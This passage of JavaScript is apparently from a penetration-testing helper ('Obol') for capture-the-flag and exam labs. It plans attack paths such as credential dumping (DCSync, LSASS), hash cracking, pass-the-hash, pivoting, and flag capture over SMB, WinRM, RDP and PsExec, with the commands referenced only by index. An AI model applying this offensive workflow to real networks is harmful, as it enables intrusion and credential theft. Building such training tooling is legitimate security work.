    if (family === 'linux' && allowed.windows && !allowed.linux && action && (action.id === 'ldap-deep-enum' || action.id === 'ad-anon-ldap-enum' || action.id === 'ldap-anon-bind')) {
      var hasAdSignal = facts && (facts.has('ad.domain_known') || facts.has('ad.dc_candidate') || facts.has('ad.domain_controller') || facts.has('kerberos.reachable') || facts.has('port:88') || facts.has('port:3268') || facts.has('port:3269'));
      if (hasAdSignal) return true;
    }
    return !!allowed[family];
  }

  function osCompatible(facts, actionOs, action) {
    return osCompatibleWithFamily(facts, hostOsFamily(facts), actionOs, action);
  }

  // ------------------------------------------------------------ pack loading --
  // In the browser, packs are provided as already-parsed JSON (fetched by the loader),
  // so loadPacks concatenates + dedupes by action id (first definition wins).
  function actionsFromPackData(packData) {
    var pid = (packData && (packData.id || packData.name)) || '';
    return (packData.actions || []).map(function (a) {
      var act = new Action(a);
      if (pid && !act.pack_id) act.pack_id = pid;
      return act;
    });
  }

  function loadPacks(packDataList) {
    var seen = {}, out = [];
    (packDataList || []).forEach(function (packData) {
      actionsFromPackData(packData).forEach(function (action) {
        if (seen[action.id]) return;
        seen[action.id] = true;
        out.push(action);
      });
    });
    return out;
  }

  var FLAG_HUNT_IDS = {
    'flag-hunt-linux': 1,
    'flag-hunt-root-linux': 1,
    'flag-hunt-windows': 1,
    'flag-hunt-root-windows': 1,
  };
  function isFlagHuntAction(a) {
    if (!a) return false;
    if (FLAG_HUNT_IDS[a.id] || a.pack_id === 'obol_flag_hunt_2026_09') return true;
    var prod = a.produces || [];
    return prod.length > 0 && prod.every(function (k) { return OBJECTIVE_FLAG_RE.test(k); });
  }

  // ------------------------------------------------------------------ planner (Cloud Worker Bridge) --
  var V2_GOALS = ["objective.flag", "objective.local_flag", "objective.root_flag", "access.admin", "access.system", "access.root", "loot.ntds"];
  var V2_GOALS_NO_FLAGS = ["access.admin", "access.system", "access.root", "loot.ntds"];
  var V2_PRIV = { "access.admin": 1, "access.system": 1, "access.root": 1, "loot.ntds": 1, "objective.flag": 1, "objective.local_flag": 1, "objective.root_flag": 1 };
  var V2_FOOTHOLD = { "foothold.linux": 1, "foothold.windows": 1, "foothold.webshell": 1, "access.shell": 1, "access.admin": 1, "access.system": 1, "access.root": 1 };
  var _V2_EMPTY_I32 = typeof Int32Array === "function" ? new Int32Array(0) : [];
  var _v2ActionMetaCache = typeof WeakMap === "function" ? new WeakMap() : null;
  var _v2ActionMetaSeq = 0;
  function v2GetActionMeta(a) {
    var prod = a.produces || [], ra = a.requires_all || [], ry = a.requires_any || [], cmds = a.commands || [];
    var cmd0Run = cmds.length && cmds[0] ? String(cmds[0].run || "") : "";
    var sigLen = (prod.length << 16) ^ (ra.length << 8) ^ ry.length ^ (cmds.length << 24);
    var canCache = !!(_v2ActionMetaCache && a && typeof a === "object");
    var m = canCache ? _v2ActionMetaCache.get(a) : null;
    if (m && m.sigLen === sigLen && m.cmd0Run === cmd0Run && m.locus === a.locus && m.aid === a.id) return m;
    var adviceOnly = prod.length > 0;
    var isObjectiveFlagOnly = prod.length > 0;
    var alwaysSpecProd = false, producesFoothold = false, producesCred = false, producesPriv = false, i, k;
    var primaryPk = [];
    for (i = 0; i < prod.length; i++) {
      k = prod[i];
      if (adviceOnly && !/^advice\./.test(k)) adviceOnly = false;
      if (isObjectiveFlagOnly && !/^(?:objective\.(?:flag|local_flag|root_flag)|proof\.captured)$/.test(k)) isObjectiveFlagOnly = false;
      if (!AUX_PRODUCED_RE.test(k)) primaryPk.push(k);
      if (k === "exploit.candidate" || k === "ad.coerced_auth" || k === "credential.netntlm") alwaysSpecProd = true;
      if (V2_FOOTHOLD[k] || k === "web.authz_bypass" || /_confirmed$/.test(k)) producesFoothold = true;
      if (k === "credential.available" || k === "credential.plaintext") producesCred = true;
      if (V2_PRIV[k]) producesPriv = true;
    }
    var settledPk = primaryPk.length ? primaryPk : prod;
    var onlyGenericMulti = true, onlyGenericCred = true;
    for (i = 0; i < settledPk.length; i++) {
      if (!GENERIC_MULTI_KINDS[settledPk[i]]) onlyGenericMulti = false;
      if (!GENERIC_CRED_ONLY_KINDS[settledPk[i]]) onlyGenericCred = false;
    }
    var reqAllCtx = new Array(ra.length), reqAnyCtx = new Array(ry.length);
    var hasCtxGate = false, reqHasFoot = false, reqHasAdmin = false;
    var aid = String(a.id || "");
    var isCrackMove = ((aid.indexOf("crack-") === 0 && aid !== "crack-identify" && aid !== "crack-hash-troubleshoot") || aid === "hashcat" || aid === "john");
    var reqHashes = isCrackMove ? [] : _V2_EMPTY_I32;
    var reqHasTgs = false, reqHasAsrep = false;
    for (i = 0; i < ra.length; i++) {
      k = ra[i];
      var ctxA = CONTEXT_SENSITIVE_KIND_RE.test(k);
      reqAllCtx[i] = ctxA;
      if (ctxA) hasCtxGate = true;
      if (k === "foothold.linux" || k === "foothold.windows") reqHasFoot = true;
      if (k === "access.admin" || k === "access.system" || k === "access.root") reqHasAdmin = true;
      if (isCrackMove && (k.indexOf("hash.") === 0 || k === "credential.netntlm" || k === "db.hashes" || k === "loot.shadow" || k === "loot.material")) {
        reqHashes.push(k);
        if (k === "hash.tgs") reqHasTgs = true;
        if (k === "hash.asrep") reqHasAsrep = true;
      }
    }
    for (i = 0; i < ry.length; i++) {
      k = ry[i];
      var ctxY = CONTEXT_SENSITIVE_KIND_RE.test(k);
      reqAnyCtx[i] = ctxY;
      if (ctxY) hasCtxGate = true;
      if (k === "foothold.linux" || k === "foothold.windows") reqHasFoot = true;
      if (k === "access.admin" || k === "access.system" || k === "access.root") reqHasAdmin = true;
      if (isCrackMove && (k.indexOf("hash.") === 0 || k === "credential.netntlm" || k === "db.hashes" || k === "loot.shadow" || k === "loot.material")) {
        reqHashes.push(k);
        if (k === "hash.tgs") reqHasTgs = true;
        if (k === "hash.asrep") reqHasAsrep = true;
      }
    }
    var cmdPrefixes = [], cmdPrefixWildcard = false;
    var cmdList = cmds.length ? cmds : [{ run: a.web_command || a.command || "" }];
    for (i = 0; i < cmdList.length; i++) {
      var rawCmd = String((cmdList[i] && (cmdList[i].web || cmdList[i].run)) || a.web_command || a.command || "").trim();
      if (!rawCmd) continue;
      var w0 = rawCmd.split(/\s+/)[0].replace(/^['"]+|['"]+$/g, "").toLowerCase();
      if (!w0 || w0.indexOf("<") >= 0 || w0.indexOf("{") >= 0 || w0.indexOf("$") >= 0) {
        cmdPrefixWildcard = true;
        break;
      }
      if (cmdPrefixes.indexOf(w0) < 0) cmdPrefixes.push(w0);
    }
    m = {
      sigLen: sigLen,
      cmd0Run: cmd0Run,
      cacheKey: (++_v2ActionMetaSeq) * 4,
      aid: a.id,
      locus: a.locus,
      locusCost: locusRank(a.locus) * 0.3,
      adviceOnly: adviceOnly,
      isObjectiveFlagOnly: isObjectiveFlagOnly,
      hasPrimaryPk: primaryPk.length > 0,
      settledPk: settledPk,
      onlyGenericMulti: onlyGenericMulti,
      onlyGenericCred: onlyGenericCred,
      alwaysSpecProd: alwaysSpecProd,
      producesFoothold: producesFoothold,
      producesCred: producesCred,
      producesPriv: producesPriv,
      earnedGates: [],
      evidenceGates: [],
      reqAllCtx: reqAllCtx,
      reqAnyCtx: reqAnyCtx,
      hasCtxGate: hasCtxGate,
      reqHasFoot: reqHasFoot,
      reqHasAdmin: reqHasAdmin,
      isCrackMove: isCrackMove,
      reqHashes: reqHashes,
      reqHasTgs: reqHasTgs,
      reqHasAsrep: reqHasAsrep,
      cmdPrefixes: cmdPrefixes,
      cmdPrefixWildcard: cmdPrefixWildcard
    };
    if (canCache) _v2ActionMetaCache.set(a, m);
    return m;
  }
  function v2EvidenceFact(g) { return false; }
  function v2ProducesFoothold(a) { return v2GetActionMeta(a).producesFoothold; }
  function v2Indicated(a, haveObj) { return false; }
  function v2Earned(a, haveObj) { return false; }
  function accessEpoch(facts) {
    if (!facts) return "anon";
    var hasFact = function (k) {
      if (typeof facts.has === "function") return facts.has(k);
      if (facts.facts && Array.isArray(facts.facts)) {
        return facts.facts.some(function (f) { return f.kind === k && f.state !== "refuted" && f.state !== "inconclusive"; });
      }
      if (Array.isArray(facts)) return facts.some(function (f) { return (f.kind || f) === k; });
      return !!facts[k];
    };
    var getValues = function (k) {
      if (typeof facts.values === "function") return facts.values(k) || [];
      if (facts.facts && Array.isArray(facts.facts)) {
        var out = [];
        facts.facts.forEach(function (f) {
          if (f.kind === k && f.state !== "refuted" && f.state !== "inconclusive" && f.value) out.push(f.value);
        });
        return out;
      }
      return [];
    };
    var adminVal = hasFact("access.root") ? "root" : (hasFact("access.system") ? "system" : (hasFact("access.admin") ? "admin" : ""));
    var fhVal = hasFact("foothold.windows") ? "win" : (hasFact("foothold.linux") ? "lin" : (hasFact("access.shell") ? "shell" : ""));
    if (fhVal === "lin" || fhVal === "win") {
      var fhUsersMap = Object.create(null);
      ["foothold.linux", "foothold.windows"].forEach(function (fk) {
        getValues(fk).forEach(function (fv) {
          if (!fv) return;
          var fu = String(fv.user || fv.identity || fv.username || "").replace(/^.*[\\/]/, "").split("@")[0].trim().toLowerCase();
          if (fu && !/^(?:root|administrator|system|nt authority\\system)$/.test(fu)) fhUsersMap[fu] = 1;
        });
      });
      var fhUserList = Object.keys(fhUsersMap).sort();
      if (fhUserList.length >= 2) fhVal += ":" + fhUserList.join(",");
    }
    var credMap = {};
    ["credential.available", "credential.validated", "credential.plaintext"].forEach(function (k) {
      getValues(k).forEach(function (v) {
        if (!v) return;
        var u = String(v.user || v.username || "").toLowerCase().trim();
        if (!u) return;
        var hasPw = !!(v.password || v.secret);
        var hasHash = !!(v.nthash || v.hash || v.ntlm);
        var secType = (hasPw && hasHash) ? "both" : (hasPw ? "pw" : (hasHash ? "hash" : "id"));
        var records = (facts.facts || []).filter(function (f) { return f.kind === k && f.value === v; });
        var scope = records.length ? records[0].scope : "";
        var id = (OBOL.facts && OBOL.facts.credentialIdentity) ? OBOL.facts.credentialIdentity(v, scope) : (scope + ":" + u);
        credMap[u + ":" + secType + ":" + id] = true;
      });
    });
    var credUsers = Object.keys(credMap).sort();
    var openHashes = [];
    if (hasFact("hash.asrep")) openHashes.push("asrep");
    if (hasFact("hash.tgs")) openHashes.push("tgs");
    if (hasFact("hash.ntlm")) openHashes.push("ntlm");
    if (hasFact("hash.crackable")) openHashes.push("crackable");
    if (!adminVal && !fhVal && credUsers.length === 0 && openHashes.length === 0) return "anon";
    var parts = [];
    if (adminVal) parts.push("adm:" + adminVal);
    if (fhVal) parts.push("fh:" + fhVal);
    if (credUsers.length > 0) parts.push("cred:" + credUsers.join(","));
    if (openHashes.length > 0) parts.push("h:" + openHashes.join(","));
    return parts.join("|") || "anon";
  }
  var _consumedCache = typeof WeakMap === "function" ? new WeakMap() : null;
  function consumedKinds(pack) {
    if (_consumedCache && _consumedCache.has(pack)) return _consumedCache.get(pack);
    var c = {};
    (pack || []).forEach(function (a) {
      (a.requires_all || []).concat(a.requires_any || []).forEach(function (k) { c[k] = 1; });
    });
    if (_consumedCache) _consumedCache.set(pack, c);
    return c;
  }
  function isReportOnly(action, pack) {
    if (!action || !action.report || action.report.severity !== "info") return false;
    var prod = action.produces || [];
    if (!prod.length) return false;
    var consumed = pack ? consumedKinds(pack) : {};
    for (var i = 0; i < prod.length; i++) if (consumed[prod[i]]) return false;
    return true;
  }
  function rankActions(facts, pack, opts) {
    return (OBOL.pack && OBOL.pack._cloudRankActions) ? OBOL.pack._cloudRankActions(facts, pack, opts) : [];
  }
  function nextActions(facts, pack, opts) {
    return rankActions(facts, pack, opts);
  }
  function nextActionsV2(facts, pack, opts) {
    return rankActions(facts, pack, opts);
  }
  function lockedActions(facts, pack, opts) {
    return (OBOL.pack && OBOL.pack._cloudLockedActions) ? OBOL.pack._cloudLockedActions(facts, pack, opts) : [];
  }
  function blockedActions(facts, pack, opts) {
    return lockedActions(facts, pack, opts).map(function (x) { return x.action; });
  }
  function planPath(facts, pack, opts) {
    return (OBOL.pack && OBOL.pack._cloudPlanPath) ? OBOL.pack._cloudPlanPath(facts, pack, opts) : { path: null, cost: Infinity, reachable: false };
  }
  // ------------------------------------------------------- Interactive Path Chooser --
  // Builds a structured multi-lane / multi-step menu model for high-choice move junctions:
  //   1. Windows & Linux Flag Capture (flag-hunt-windows, flag-hunt-root-windows, flag-hunt-linux, flag-hunt-root-linux)
  //   2. Interactive Shells & Remote Execution (win-interactive-shell, lateral-exec, own-domain-pth, fix-no-tty)
  //   3. Post-Admin Credential Dumping (dcsync, dump-secrets, lsass-dump-onbox)
  //   4. Offline Hash Cracking (crack-tgs, crack-kerberoast, crack-asrep, crack-asrep-offline, crack-ntlm, crack-netntlmv2)
  //   5. File / Tool Staging & Enumeration (windows-enum, linux-enum, bloodhound-collect, ad-path-manual)
  //   6. Pivoting & Tunneling (ligolo-tunnel-pivot, pivot-ligolo, pivot-chisel-socks, pivot-ssh-portforward)
  var PATH_CHOOSER_IDS = {
    'flag-hunt-windows': 'flag-capture',
    'flag-hunt-root-windows': 'flag-capture',
    'flag-hunt-linux': 'flag-capture',
    'flag-hunt-root-linux': 'flag-capture',
    'win-interactive-shell': 'interactive-shell',
    'lateral-exec': 'interactive-shell',
    'own-domain-pth': 'interactive-shell',
    'fix-no-tty': 'interactive-shell',
    'dcsync': 'cred-dump',
    'dump-secrets': 'cred-dump',
    'lsass-dump-onbox': 'cred-dump',
    'crack-tgs': 'hash-cracking',
    'crack-kerberoast': 'hash-cracking',
    'crack-asrep': 'hash-cracking',
    'crack-asrep-offline': 'hash-cracking',
    'crack-ntlm': 'hash-cracking',
    'crack-netntlmv2': 'hash-cracking',
    'windows-enum': 'enum-staging',
    'linux-enum': 'enum-staging',
    'bloodhound-collect': 'enum-staging',
    'ad-path-manual': 'enum-staging',
    'smb-share-inventory': 'enum-staging',
    'gpp-passwords': 'enum-staging',
    'ligolo-tunnel-pivot': 'pivoting',
    'pivot-ligolo': 'pivoting',
    'pivot-chisel-socks': 'pivoting',
    'pivot-ssh-portforward': 'pivoting',
  };

  var ACTION_TO_DECK = {
    'flag-hunt-windows': { tabId: 'flags', laneId: 'user-onhost-proof' },
    'flag-hunt-root-windows': { tabId: 'flags', laneId: 'both-flags-onhost' },
    'flag-hunt-linux': { tabId: 'flags', laneId: 'linux-user-ssh' },
    'flag-hunt-root-linux': { tabId: 'flags', laneId: 'linux-root-proof' },
    'win-interactive-shell': { tabId: 'shells', laneId: 'shell-winrm' },
    'freeswitch-esl': { tabId: 'shells', laneId: 'shell-freeswitch-callback' },
    'lateral-exec': { tabId: 'shells', laneId: 'shell-admin-exec' },
    'own-domain-pth': { tabId: 'shells', laneId: 'shell-admin-exec' },
    'fix-no-tty': { tabId: 'shells', laneId: 'shell-ssh' },
    'dcsync': { tabId: 'persistence', laneId: 'persist-hash-dump' },
    'dump-secrets': { tabId: 'persistence', laneId: 'persist-hash-dump' },
    'lsass-dump-onbox': { tabId: 'persistence', laneId: 'persist-hash-dump' },
    'crack-tgs': { tabId: 'credops', laneId: 'credops-kerberoast' },
    'crack-kerberoast': { tabId: 'credops', laneId: 'credops-kerberoast' },
    'crack-asrep': { tabId: 'credops', laneId: 'credops-asreproast' },
    'crack-asrep-offline': { tabId: 'credops', laneId: 'credops-asreproast' },
    'crack-ntlm': { tabId: 'credops', laneId: 'credops-validate' },
    'crack-netntlmv2': { tabId: 'credops', laneId: 'credops-validate' },
    'windows-enum': { tabId: 'shares', laneId: 'shares-stage-tools' },
    'linux-enum': { tabId: 'shares', laneId: 'shares-stage-tools' },
    'bloodhound-collect': { tabId: 'credops', laneId: 'credops-acl-bh' },
    'ad-path-manual': { tabId: 'credops', laneId: 'credops-acl-bh' },
    'smb-share-inventory': { tabId: 'shares', laneId: 'shares-custom-gpp' },
    'gpp-passwords': { tabId: 'shares', laneId: 'shares-custom-gpp' },
    'ligolo-tunnel-pivot': { tabId: 'shares', laneId: 'shares-stage-tools' },
    'pivot-ligolo': { tabId: 'shares', laneId: 'shares-stage-tools' },
    'pivot-chisel-socks': { tabId: 'shares', laneId: 'shares-stage-tools' },
    'pivot-ssh-portforward': { tabId: 'shells', laneId: 'shell-ssh' }
  };

  function hasPathChooser(action) {
    var id = action && (typeof action === 'string' ? action : action.id);
    return !!(id && PATH_CHOOSER_IDS[id]);
  }

  function buildPathChooser(action, facts, params, filled, eng) {
    if (!action || !action.id || !PATH_CHOOSER_IDS[action.id]) return null;
    eng = eng || ((root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function') ? root.OBOL.store.active() : null) || {};
    params = params || (action.resolvedContext && action.resolvedContext.params) || eng.params || {};
    facts = facts || (action.resolvedContext && action.resolvedContext.facts) || ((root.OBOL && root.OBOL.store && typeof root.OBOL.store.factSet === 'function') ? root.OBOL.store.factSet() : null);
    if (!filled && root.OBOL && root.OBOL.command && typeof root.OBOL.command.fillAll === 'function') {
      var ws = (root.OBOL.workspace && typeof root.OBOL.workspace.tokens === 'function') ? root.OBOL.workspace.tokens(eng) : undefined;
      filled = root.OBOL.command.fillAll(action, facts, { params: params, profile: eng.profile, workspace: ws });
    }
    filled = filled || [];
    var ctx = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.buildContext === 'function')
      ? root.OBOL.command.buildContext(facts, { action: action, params: params, profile: eng.profile })
      : (params || {});
    var activities = Array.isArray(eng.activities) ? eng.activities : [];
    var target = action.contextTarget || params.target || ctx.target || '';
    var epoch = facts ? accessEpoch(facts) : 'anon';

    var openPorts = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.openPorts === 'function' && facts)
      ? root.OBOL.command.openPorts(facts) : [];
    var hasPortScan = openPorts.length > 0;
    var allFacts = (root.OBOL && root.OBOL.store && typeof root.OBOL.store.factSet === 'function')
      ? root.OBOL.store.factSet()
      : facts;
    function hasFact(k) { return !!(facts && typeof facts.has === 'function' && facts.has(k)); }
    function factVals(k) { return (facts && typeof facts.values === 'function') ? (facts.values(k) || []) : []; }
    function hasAnyFact(k) { return hasFact(k) || !!(allFacts && typeof allFacts.has === 'function' && allFacts.has(k)); }
    function allFactVals(k) {
      var a = (allFacts && typeof allFacts.values === 'function') ? (allFacts.values(k) || []) : [];
      return a.length ? a : factVals(k);
    }
    function isPortOpen(p) {
      if (hasFact('port:' + p)) return true;
      if (openPorts.indexOf(p) >= 0) return true;
      return !hasPortScan;
    }

    var winrmOpen = hasFact('port:5985') || hasFact('port:5986') || openPorts.indexOf(5985) >= 0 || openPorts.indexOf(5986) >= 0 || hasFact('service.winrm') || hasFact('winrm.reachable') || hasFact('host.winrm_enabled') || hasFact('winrm.authenticated');
    var rdpOpen = hasFact('port:3389') || openPorts.indexOf(3389) >= 0 || hasFact('service.rdp') || hasFact('rdp.reachable') || hasFact('host.rdp_enabled') || hasFact('rdp.authenticated');
    var smbOpen = isPortOpen(445) || isPortOpen(139) || hasFact('service.smb') || hasFact('smb.reachable') || hasFact('smb.authenticated') || hasFact('smb.shares');
    var sshOpen = isPortOpen(22) || hasFact('service.ssh') || hasFact('ssh.reachable') || hasFact('ssh.authenticated');
    var hasAdmin = hasFact('access.admin') || hasFact('access.system') || hasFact('access.root') || hasFact('access.admin_shell')
      || !!(ctx.dahash || params.dahash);
    var hasWinShell = hasFact('foothold.windows') || hasFact('access.desktop') || hasFact('access.admin_shell') || hasFact('access.shell');
    var hasLinShell = hasFact('foothold.linux') || hasFact('access.shell') || hasFact('access.root');
    var useNtHash = !!(ctx.nthash && !ctx.password);
    var useDaHash = !!(ctx.dahash && (!ctx.password || /^administrator$/i.test(ctx.user || '')));

    var localFlagCaptured = hasFact('objective.local_flag');
    var rootFlagCaptured = hasFact('objective.root_flag');
    var localFlagOnHost = factVals('objective.local_flag').some(function (v) { return v && v.on_host === true; });
    var rootFlagOnHost = factVals('objective.root_flag').some(function (v) { return v && v.on_host === true; });
    var localFlagRemoteOnly = localFlagCaptured && !localFlagOnHost;
    var localFlagSweptEmptyPc = hasFact('host.user_flag_sweep_empty') || hasFact('host.system_flag_sweep_complete');
    var needsBothFlagsOnHost = (!localFlagCaptured && !localFlagSweptEmptyPc) || localFlagRemoteOnly;

    var localPathKnown = hasFact('objective.flag_located_local')
      || factVals('objective.flag_located').some(function (v) { return v && v.slot === 'local'; })
      || !!(ctx.flag_path_local && ctx.flag_path_local.indexOf('{{') < 0);
    var rootPathKnown = hasFact('objective.flag_located_root')
      || factVals('objective.flag_located').some(function (v) { return v && v.slot === 'root'; })
      || !!(ctx.flag_path_root && ctx.flag_path_root.indexOf('{{') < 0);

    var id = action.id;
    var category = PATH_CHOOSER_IDS[id];
    var launcherTitle = 'Choose Your Path';
    var launcherSub = 'Pick your preferred method below - run steps one by one or run the whole sequence and paste once.';
    var callout = null;
    var rawGroups = [];

    if (id === 'flag-hunt-windows') {
      launcherSub = 'Grab user.txt remotely from Kali, or open an interactive session on the host for an exam proof screenshot.';
      var winSshReady = !!(sshOpen && hasFact('ssh.authenticated'));
      var nonAdminClosedShells = !hasAdmin && !winrmOpen && !rdpOpen && !winSshReady && !hasWinShell;
      if (nonAdminClosedShells) {
        callout = {
          kind: 'info',
          title: 'Standard User · Interactive Shell Ports (5985 / 3389) Currently Closed',
          body: 'Non-admin domain users cannot spawn SMB/WMI services or enable RDP/WinRM remotely. Grab user.txt via "SMB Share Spider + Download" now - once you escalate to Administrator, Obol will automatically highlight "Capture Both User + Root Flags On-Host" so you get both exam proof screenshots in one shot.'
        };
      }
      rawGroups = [
        {
          id: 'remote',
          icon: 'zap',
          label: 'Remote Flag Grab (From Kali)',
          lanes: [
            {
              id: 'smb-share',
              label: 'SMB Share Spider + Download',
              portLabel: 'Port 445',
              doneWhen: function () { return localFlagCaptured; },
              lockedWhen: function () { return !smbOpen; },
              lockBadge: 'Port 445 Closed',
              steps: [
                {
                  title: 'Locate User Flag on SMB Share',
                  sub: 'Spiders the Users share from Kali to discover the exact path to user.txt.',
                  cmdIndex: 16,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Download & Print User Flag via smbclient',
                  sub: 'Downloads and prints user.txt from the discovered share path.',
                  cmdIndex: 17,
                  doneWhen: function () { return localFlagCaptured; }
                }
              ]
            },
            {
              id: 'winrm-remote',
              label: 'WinRM Remote Locate + Read',
              portLabel: 'Port 5985',
              doneWhen: function () { return localFlagCaptured; },
              lockedWhen: function () { return !winrmOpen; },
              lockBadge: 'Port 5985 Closed',
              lockReason: 'Port 5985 (WinRM) is closed on this host. Use SMB Share Spider + Download, or enable WinRM once you have Admin.',
              steps: [
                {
                  title: 'Locate User Flag Remotely over WinRM',
                  sub: 'Searches C:\\Users for user.txt over WinRM without opening an interactive shell.',
                  cmdIndex: 13,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Read User Flag Remotely over WinRM',
                  sub: 'Reads the discovered user.txt path directly over WinRM.',
                  cmdIndex: useNtHash ? 15 : 14,
                  doneWhen: function () { return localFlagCaptured; }
                }
              ]
            },
            {
              id: 'smb-exec-remote',
              label: 'SMB Remote Exec Sweep',
              portLabel: 'Port 445 · Admin',
              doneWhen: function () { return localFlagCaptured; },
              lockedWhen: function () { return !hasAdmin; },
              lockBadge: 'Needs Admin',
              lockReason: 'nxc smb -x requires Local Administrator rights. Standard users should use SMB Share Spider + Download instead.',
              steps: [
                {
                  title: 'Sweep All Desktops via SMB Command Execution',
                  sub: 'Scans every user Desktop for user.txt / local.txt in under 1 second.',
                  cmdIndex: useDaHash ? 19 : 18,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Download Located Flag via SMB',
                  sub: 'Retrieves and prints the located user flag.',
                  cmdIndex: 17,
                  doneWhen: function () { return localFlagCaptured; }
                }
              ]
            }
          ]
        },
        {
          id: 'onhost',
          icon: 'host',
          label: 'Get On Host & Capture Proof',
          lanes: [
            {
              id: 'winrm-shell',
              label: 'Connect over WinRM (Evil-WinRM)',
              portLabel: 'Port 5985',
              doneWhen: function () { return localFlagOnHost; },
              lockedWhen: function () { return !winrmOpen; },
              lockBadge: 'Port 5985 Closed',
              lockReason: hasAdmin ? 'Port 5985 is currently closed. Pick "Enable WinRM -> Connect" to open it remotely!' : 'Port 5985 is closed and enabling WinRM remotely requires Local Administrator rights.',
              steps: [
                {
                  title: 'Connect Interactive WinRM Shell',
                  sub: 'Opens an interactive Evil-WinRM PowerShell session on the target.',
                  cmdIndex: useNtHash ? 1 : 0,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('winrm.authenticated') && hasWinShell; }
                },
                {
                  title: 'Locate User Flag Path in Shell',
                  sub: 'Finds the exact path to user.txt across user Desktops.',
                  cmdIndex: 10,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Capture On-Host Proof (whoami + ipconfig + user.txt)',
                  sub: 'Run inside Evil-WinRM and paste back (or screenshot) for your report.',
                  cmdIndex: 12,
                  doneWhen: function () { return localFlagOnHost; }
                }
              ]
            },
            {
              id: 'enable-winrm-shell',
              label: 'Enable WinRM -> Connect Evil-WinRM',
              portLabel: '445 -> 5985',
              doneWhen: function () { return localFlagOnHost; },
              lockedWhen: function () { return !hasAdmin && !winrmOpen; },
              lockBadge: 'Needs Admin',
              lockReason: 'Enabling WinRM and firewall rules remotely over SMB requires Local Administrator rights.',
              steps: [
                {
                  title: 'Enable WinRM & Firewall Rule Remotely',
                  sub: 'Adds your user to Remote Management Users and opens WinRM (5985).',
                  cmdIndex: 6,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return winrmOpen && !hasFact('host.winrm_enabled'); },
                  alreadyOpenBadge: 'Port 5985 Open',
                  doneWhen: function () { return hasFact('host.winrm_enabled'); }
                },
                {
                  title: 'Connect over WinRM (Evil-WinRM)',
                  sub: 'Log into your newly enabled WinRM session.',
                  cmdIndex: useNtHash ? 1 : 0,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('winrm.authenticated') && hasWinShell; }
                },
                {
                  title: 'Locate User Flag Path in Shell',
                  sub: 'Finds the exact path to user.txt across user Desktops.',
                  cmdIndex: 10,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Capture On-Host Proof (whoami + ipconfig + user.txt)',
                  sub: 'Prints identity, IP configuration, and user.txt in one frame.',
                  cmdIndex: 12,
                  doneWhen: function () { return localFlagOnHost; }
                }
              ]
            },
            {
              id: 'enable-rdp-shell',
              label: 'Enable RDP -> Connect over RDP',
              portLabel: '445 -> 3389',
              doneWhen: function () { return localFlagOnHost; },
              lockedWhen: function () { return !hasAdmin && !rdpOpen; },
              lockBadge: rdpOpen ? 'Ready' : 'Port 3389 Closed (Needs Admin)',
              lockReason: 'Port 3389 (RDP) is closed and enabling RDP via registry/firewall requires Local Administrator rights.',
              steps: [
                {
                  title: 'Enable RDP, Group Access & Firewall Remotely',
                  sub: 'Adds your user to Remote Desktop Users, enables TermService, and opens port 3389.',
                  cmdIndex: 6,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return rdpOpen && !hasFact('host.rdp_enabled'); },
                  alreadyOpenBadge: 'Port 3389 Open',
                  doneWhen: function () { return hasFact('host.rdp_enabled'); }
                },
                {
                  title: 'Connect over RDP (xfreerdp)',
                  sub: 'Launches an interactive RDP desktop session on the target.',
                  cmdIndex: 2,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('rdp.authenticated'); }
                },
                {
                  title: 'Locate User Flag Across Desktops',
                  sub: 'Finds the exact user.txt path in under 1 second.',
                  cmdIndex: 9,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Capture On-Host Proof Inside RDP Command Prompt',
                  sub: 'Run inside cmd.exe on the RDP desktop to print identity, IP, and user.txt.',
                  cmdIndex: 11,
                  doneWhen: function () { return localFlagOnHost; }
                }
              ]
            },
            {
              id: 'wmi-psexec-shell',
              label: 'WMI / PsExec Interactive Shell',
              portLabel: 'Ports 135 / 445 · Admin',
              doneWhen: function () { return localFlagOnHost; },
              lockedWhen: function () { return !hasAdmin; },
              lockBadge: 'Needs Admin',
              lockReason: 'impacket-wmiexec and impacket-psexec require Local Administrator privileges on the target.',
              steps: [
                {
                  title: 'Connect via WMI Semi-Interactive Shell',
                  sub: 'Spawns a C:\\> prompt over WMI/SMB (works even when WinRM 5985 and RDP 3389 are closed).',
                  cmdIndex: 3,
                  ignoreSettled: true,
                  doneWhen: function () { return hasWinShell; }
                },
                {
                  title: 'Locate User Flag Across Desktops',
                  sub: 'Finds the exact user.txt path in under 1 second.',
                  cmdIndex: 9,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Capture On-Host Proof (whoami + hostname + ipconfig + user.txt)',
                  sub: 'Run inside your C:\\> shell and paste the output back.',
                  cmdIndex: 11,
                  doneWhen: function () { return localFlagOnHost; }
                }
              ]
            },
            {
              id: 'ssh-shell',
              label: 'Windows OpenSSH Interactive Shell',
              portLabel: 'Port 22',
              doneWhen: function () { return localFlagOnHost; },
              lockedWhen: function () { return !(sshOpen && hasFact('ssh.authenticated')); },
              lockBadge: 'Needs SSH Auth',
              lockReason: 'Requires an authenticated Windows OpenSSH login on port 22.',
              steps: [
                {
                  title: 'Connect via Windows OpenSSH',
                  sub: 'Opens an interactive Windows shell over SSH when WinRM is unavailable or denied.',
                  cmdIndex: 23,
                  ignoreSettled: true,
                  doneWhen: function () { return hasWinShell; }
                },
                {
                  title: 'Locate User Flag Across Desktops',
                  sub: 'Finds the exact user.txt path in under 1 second.',
                  cmdIndex: 9,
                  doneWhen: function () { return localPathKnown; }
                },
                {
                  title: 'Capture On-Host Proof (whoami + hostname + ipconfig + user.txt)',
                  sub: 'Run inside your SSH shell and paste the output back.',
                  cmdIndex: 11,
                  doneWhen: function () { return localFlagOnHost; }
                }
              ]
            }
          ]
        }
      ];
    } else if (id === 'flag-hunt-root-windows') {
